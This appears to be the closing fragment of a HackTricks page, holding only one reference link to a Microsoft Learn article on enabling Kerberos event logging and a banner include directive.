- [22] [Microsoft Learn - 启用 Kerberos 事件日志记录](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/enable-kerberos-event-logging)


{{#include ../../banners/hacktricks-training.md}}
